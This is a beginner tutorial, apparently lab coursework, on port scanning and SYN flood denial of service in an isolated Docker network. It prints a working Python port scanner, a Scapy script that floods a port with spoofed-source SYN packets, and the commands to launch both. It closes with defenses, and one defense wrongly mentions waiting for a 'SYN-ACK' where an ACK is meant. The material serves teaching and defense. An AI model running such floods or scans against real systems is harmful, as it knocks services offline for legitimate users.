# 🎓 Beginner-Friendly Guide to Experiment 16: Port Scanning & SYN Flood DoS Attack

Welcome! This document explains **everything** happening in Experiment 16 in plain, simple English. Whether you are a total beginner or looking for a clear refresher, this guide breaks down every concept, script, packet, diagram, and tool step-by-step.

---

## 💡 1. The Real-World Analogy (What is Happening Here?)

Imagine a large **apartment building** with 65,535 doors (representing computer **ports**):

1. **Phase 1 — Port Scanning (The Scout):**
   * An intruder walks down the hallway and **knocks on every door** one by one.
   * If someone opens the door and says *"Hello?"* (SYN-ACK packet), the intruder marks down: **"Door 8080 is OPEN!"**
   * If the door is locked or nobody answers, they move on.

2. **Phase 2 — SYN Flood DoS Attack (The Overwhelmer):**
   * Once the intruder knows **Door 8080** is open, they call the building receptionist **50 times per second** using 50 **fake caller IDs** (spoofed source IPs).
   * For every call, the receptionist answers: *"Hold on, let me write down your name..."* (allocating a memory slot in the connection table).
   * The receptionist waits on hold for the fake caller to reply. Because the caller IDs are fake, **nobody ever replies**.
   * Soon, all phone lines and waiting slots are full. When a real resident tries to make a phone call, they get a **busy signal** and are blocked out! This is **Denial of Service (DoS)**.

---

## 🔍 2. "What Thing Is What?" (Glossary of Key Terms)

| Term | What It Means in Simple Words |
| :--- | :--- |
| **IP Address** | The "home address" of a computer on a network (e.g., `10.0.0.8` for Victim, `10.0.0.3` for Attacker). |
| **Port** | A numbered "doorway" (0 to 65535) on a computer used by specific apps (e.g., Port 80 for Web, Port 22 for SSH, Port 8080 for Netcat). |
| **TCP (Transmission Control Protocol)** | A reliable standard for sending data over the internet that requires a formal "handshake" before sending data. |
| **TCP 3-Way Handshake** | The 3 steps to start a TCP connection: `SYN` (Hello?) → `SYN-ACK` (Hello back!) → `ACK` (Connected!). |
| **SYN Packet** | "Synchronize" packet — the initial request sent to open a new connection. |
| **SYN-ACK Packet** | "Synchronize-Acknowledge" — the server's reply saying "I got your request, I'm ready." |
| **ACK Packet** | "Acknowledge" — final confirmation from client completing the connection handshake. |
| **RST Packet** | "Reset" — a packet sent when a port is CLOSED, telling the sender to go away. |
| **Spoofed IP** | A fake source IP address stamped onto a packet to hide the attacker's true identity. |
| **SYN Backlog Queue** | The server's memory buffer holding half-opened connections while waiting for final `ACK`s. |
| **Scapy** | A Python library used by security professionals to craft and send raw custom network packets. |
| **Netcat (`nc`)** | A simple networking tool that acts like a basic server or client to send/receive raw text over ports. |
| **Docker Container** | A lightweight, isolated virtual environment running a Linux OS instance on a shared kernel. |

---

## 🏗️ 3. Lab Network Architecture

All scripts run inside isolated **Docker Containers** connected via a virtual bridge network:

```text
+------------------------------------------------------------------+
|                     HOST MACHINE (Windows/Linux)                 |
|  +--------------------------------------------------------------+|
|  |           Docker Bridge Network: lab_net (10.0.0.0/24)       ||
|  |                                                              ||
|  |   +-----------------+         +---------------------+       ||
|  |   |  attacker_node  |         |     victim_node     |       ||
|  |   |  IP: 10.0.0.3   |========>|  IP: 10.0.0.8       |       ||
|  |   |  Capabilities:  | Raw TCP |  Runs:              |       ||
|  |   |  NET_RAW        | Packets |  nc -lvkp 8080      |       ||
|  |   |  NET_ADMIN      |         |  (Port 8080 Open)   |       ||
|  |   +-----------------+         +---------------------+       ||
|  +--------------------------------------------------------------+|
+------------------------------------------------------------------+
```

---

## ⚙️ 4. Detailed Step-by-Step Breakdown of Code & Files

### File 1: `port_scan.py` (The Port Scanner)
This Python script scans a target host (`10.0.0.8`) across a range of ports (e.g., 8000 to 8100) to find open ports.

```python
# Iterates through every port in the range
for testport in range(start_port, end_port+1):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(0.1) # Wait only 100 milliseconds per port
    try:
        sock.connect((dst_host, testport)) # Try TCP connection
        open_ports.append(testport)        # Connection succeeded = Port OPEN!
        print(testport, end=" ", flush=True)
    except:
        print(".", end="", flush=True)      # Failed/Timed out = Port CLOSED
    sock.close()
```

#### How `port_scan.py` Works:
1. Opens a socket connection to `dst_host` on `testport`.
2. If `sock.connect()` succeeds, the victim returned `SYN-ACK` $\rightarrow$ Port is **OPEN**.
3. If it throws an exception or times out, the victim returned `RST` or nothing $\rightarrow$ Port is **CLOSED**.
4. Reads `/etc/services` to translate port numbers to service names (e.g. `8080/tcp` $\rightarrow$ `http-alt`).
5. Saves all discovered open ports into `openports.txt`.

---

### File 2: `DoS5.py` (The SYN Flood Attack Script)
This Python script uses **Scapy** to craft and send raw `SYN` packets with fake source IP addresses.

```python
for i in range(count):
    # Layer 3 (IP): Set fake source IP (e.g. 10.0.0.99) & victim IP (10.0.0.8)
    ip_header = IP(src=srcIP, dst=destIP)
    
    # Layer 4 (TCP): Set flag to 'S' (SYN), random source port, target port (8080)
    tcp_header = TCP(flags="S", sport=RandShort(), dport=destPort)
    
    # Combine headers into a complete packet
    packet = ip_header / tcp_header
    
    # Send packet out onto the network interface
    send(packet, verbose=False)
```

#### How the SYN Flood Works (Step-by-Step Flow):

```text
Attacker (10.0.0.3)           Victim (10.0.0.8)             Fake IP (10.0.0.99)
     |                               |                               |
     |--- 1. SYN (src: 10.0.0.99) -->|                               |
     |                               |-- 2. SYN-ACK (dst: 10.0.0.99)->| (Lost/Ignored)
     |                               |                               |
     |   [Victim allocates slot in   |                               |
     |    SYN backlog table and      |                               |
     |    waits 75s for ACK...]      |                               |
     |                               |                               |
     |--- 3. SYN (src: 10.0.0.99) -->|                               |
     |--- 4. SYN (src: 10.0.0.99) -->|                               |
     |    (Repeated 50+ times)       |                               |
     |                               |                               |
                               [SYN BACKLOG TABLE
                                FULL! ALL NEW
                                CONNECTIONS DROPPED]
```

1. **Step 1:** Attacker crafts a TCP packet with `flags="S"` (SYN) and a spoofed IP `10.0.0.99`.
2. **Step 2:** Victim receives the SYN on port 8080, allocates a connection slot in its memory table, and sends a `SYN-ACK` back to `10.0.0.99`.
3. **Step 3:** Since `10.0.0.99` is fake (or doesn't know about the request), no `ACK` packet is ever returned.
4. **Step 4:** The connection slot remains **Half-Open** until it times out (~75 seconds).
5. **Step 5:** Attacker sends dozens/thousands of these per second. The victim's connection table becomes **100% full**, denying access to legitimate users!

---

## 📊 5. Expected Results & Verification

| Action | Command | What You Observe |
| :--- | :--- | :--- |
| **Port Scan** | `python3 port_scan.py 10.0.0.8 8000 8100` | Output shows dots for closed ports and prints `8080` when found. Saves `8080` to `openports.txt`. |
| **Launch Attack** | `python3 DoS5.py 10.0.0.99 10.0.0.8 8080 50` | Sends 50 raw SYN packets. Victim CPU/memory load rises, SYN queue fills. |
| **Packet Capture** | `tcpdump -vvv -nn -i eth0 host 10.0.0.8` | Shows flood of packets with `[S]` flag from `10.0.0.99:xxxx` to `10.0.0.8:8080` with **zero `[A]` (ACK) replies**. |

---

## 🛡️ 6. How Real Networks Defend Against SYN Floods

1. **SYN Cookies:** The server doesn't allocate memory when a `SYN` arrives. Instead, it encodes connection details into the TCP Sequence Number of the `SYN-ACK`. Memory is allocated only if a valid `ACK` returns!
2. **Firewall Rate Limiting:** Limit the number of `SYN` packets allowed from a single IP per second (`iptables -A INPUT -p tcp --syn -m limit --limit 1/s -j ACCEPT`).
3. **Reduced SYN-ACK Timeout:** Shorten the time a server waits for a `SYN-ACK` response before discarding the half-open slot.

---

## 🌟 Summary Checklist
* ✅ **Port scanning** reveals where servers are listening.
* ✅ **SYN Flooding** exploits TCP's 3-way handshake by leaving connections half-open.
* ✅ **Scapy** allows crafting custom packets with spoofed IPs.
* ✅ **Docker isolation** ensures attack tests remain 100% safe.
